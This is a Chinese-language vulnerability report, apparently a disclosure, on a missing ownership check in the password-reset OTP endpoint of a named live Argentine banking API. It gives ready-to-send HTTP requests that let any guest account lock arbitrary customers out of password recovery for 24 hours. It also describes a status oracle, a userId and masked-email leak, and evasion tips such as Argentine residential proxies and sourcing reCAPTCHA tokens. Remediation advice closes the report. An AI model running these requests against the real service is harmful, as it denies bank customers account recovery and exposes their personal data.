# hb3 自助改密 OTP 端点越权：任意 guest 可锁定他人改密 24h（+ 状态 oracle）

## 一句话
`POST /api/usuarios/{usuarioId}/activacion/rp/token` 只校验「持有任意有效 JWT」，不校验 JWT 与路径 `usuarioId` 的归属；
失败计数累计在**目标用户（受害者）的改密状态**上，3 次错误即 `409 USR_BLP005_ERROR_MAXIMO_INTENTOS_TOKEN`（24 小时不可再用）。
`/api/usuarios/autenticacion/{id}/token/rp/reenvio` 重投不清零计数。

## 影响
- **DoS（主）**：任意自注册访客对任意客户 userId 连提 3 个错误 OTP 即锁死其密码找回 24h，可反复触发。
- **状态 oracle**：`400 USR_ACT001` = 在改密流程且未锁；`403 USR_BLP012` = 不在流程；`409 USR_BLP005` = 已锁。
- **信息泄露（配合链）**：仅需 reCAPTCHA 的 `blanqueo/solicitud` 会返回 userId 与客户掩码邮箱。
- 不能直接接管：OTP 只投递到受害者注册邮箱，缺归属校验的利用价值限于「已知 OTP 时可用 guest 身份完成他人重置」。

## 前置条件
1. 目标 hb3 API 公网可达（本例 `https://hb3.redlink.com.ar`）。
2. 出口为阿根廷 IP（用 AR 住宅代理）；本机挂代理时 curl 加 `--noproxy '*'` / Python `trust_env=False`。
3. 一个自注册 guest 账号（`POST /api/usuarios/autenticacion/credenciales` 注册，`activo=false` 也能登录）。
4. 目标 userId 处于改密态：先对目标 CUIL 调
   `POST /api/usuarios/autenticacion/clave/blanqueo/solicitud`
   body `{"cuil":"<CUIL>","tokenCaptcha":"<enterprise token>","recaptchaAction":"resetPass"}`
   → 200 返回 `userId` / 掩码邮箱。

## 步骤与请求

### 1) 取得 guest JWT
```http
POST /api/usuarios/autenticacion/login HTTP/1.1
Host: hb3.redlink.com.ar
Content-Type: application/json

{"nombreUsuario":"<guest>","clave":"<REDACTED>"}
```
→ `200`，JWT 在响应头 `Authorization`（约 361B）。
设备头需齐：`x-fiid`、`x-app-version`、`x-channel-id`、`x-device-fingerprint`、`x-request-id`、`x-tracking-id`，缺头易 401。

### 2) 对受害者提交错误 OTP（计数累加 → 触发锁定）
```http
POST /api/usuarios/<VICTIM_USER_ID>/activacion/rp/token HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <guest JWT>
Content-Type: application/json

{"token":"111111"}
```
- 第 1、2 次 → `400 {"code":"USR_ACT001_ERROR_TOKEN_INVALIDO"}`
- 第 3 次（阈值 `cantMaxIntentErroneosCambiarClave=3`，含此前已消耗的一次）→
```json
HTTP 409
{"code":"USR_BLP005_ERROR_MAXIMO_INTENTOS_TOKEN",
 "message":"Alcanzaste la cantidad de intentos permitidos. Podrás hacerlo nuevamente en 24 hs.",
 "visible":true}
```

### 3) 重投不清零
```http
POST /api/usuarios/autenticacion/<VICTIM_USER_ID>/token/rp/reenvio HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <guest JWT>
Content-Length: 0
```
→ `409` 同一 `USR_BLP005`；响应不含掩码邮箱 / 新 hashOperacion / Retry-After。之后继续错码仍全 409。

### 4) 反证：锁定绑定受害者状态而非调用者
```http
POST /api/usuarios/<GUEST_OWN_ID>/activacion/rp/token HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <同一 guest JWT>
Content-Type: application/json

{"token":"123456"}
```
→ `403 {"code":"USR_BLP012_ERROR_PASO_INVALIDO"}`（≠409）⇒ 锁不在 guest 身上，可对任意处于改密流程的客户反复锁定。

## 判据
| 响应 | 含义 |
|---|---|
| 400 `USR_ACT001_ERROR_TOKEN_INVALIDO` | userId 在改密流程、未锁，本次计数 +1 |
| 409 `USR_BLP005_ERROR_MAXIMO_INTENTOS_TOKEN`（含 "24 hs"） | 已锁 24h，DoS 成立 |
| 403 `USR_BLP012_ERROR_PASO_INVALIDO` | userId 不在改密流程（**不是**归属校验生效） |
| 403 `USR_ACT000_ERROR_PASO_INVALIDO` | 该端点/阶段不适用 |

## 失败常见原因
- 非 AR 出口 → 风控拦截或 4xx，先换 AR 住宅代理复测。
- 缺设备头 → 401，按 HttpInterceptor 补齐。
- 403 BLP012 → 目标当前不在改密态，需先 `blanqueo/solicitud`；该接口受 reCAPTCHA v3 score 限制，常见 `400 USR_SCORE_CONFLIC_RECAPTCHA`（用同源浏览器取证 enterprise token）。
- 想靠猜码接管 → 不可行：OTP 仅 120s 有效、最多 3 次校验。

## 未验证 / 边界
- 「新 solicitud 是否清零 24h 计数」「3 次限制能否并发绕过」未验证（8 次 solicititud 均被 reCAPTCHA score 拒绝，属未取证而非阴性）。
- 同族端点均被拦：`preguntas/solicitar|validacion` → 403 USR_ACT000；`/api/cuentas/usuario/{id}` → 503 CTA_SEC000；`/api/tarjetas/tc/usuario/{id}` → 400 TARJETAS_VLDTN01。

## 修复建议
1. `rp/token` 与 `token/rp/reenvio` 校验 JWT subject 与路径 `usuarioId` 一致，非本人 403。
2. 失败计数按「调用者 + 目标」维度并独立限速，锁定不得阻断受害者重新发起。
3. 不以 reCAPTCHA score 作为唯一防护；敏感动作加会话/设备绑定与服务端限速。
4. 统一响应码去除状态 oracle；solicitud 响应移除 userId / 掩码邮箱。